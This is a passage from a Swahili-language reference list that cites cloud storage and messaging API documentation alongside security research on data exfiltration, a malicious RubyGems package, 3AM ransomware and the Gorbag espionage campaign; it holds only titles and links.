- [8] [Kupakia vipengee kwa kutumia URL zilizotiwa saini mapema - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: Kutumia kipengele cha Anwani Inayopendelewa na Seva cha QUIC kutekeleza mashambulizi ya kutoa data nje](https://arxiv.org/abs/2505.05292)
- [10] [Weka Blob (REST API) - Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Hati za Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – Uchunguzi wa RubyGems na RubyDoc](https://www.rubyhack.ai/)
- [13] [Utafiti wa Usalama wa JFrog – Uchambuzi wa GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [API ya RubyGems.org – mbinu za gem na webhook](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM Yashambulia Shule za Ulaya](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)
- [16] [Virus Bulletin - Gorbag: Orcs kwenye mpaka (ripoti ya kiufundi)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [17] [Utafiti wa ESET - Gorbag: Orcs kwenye mpaka wakikusanya taarifa za kijasusi kutoka Ukrainia](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
- [18] [API ya Telegram Bot - tumaHati](https://core.telegram.org/bots/api#senddocument)
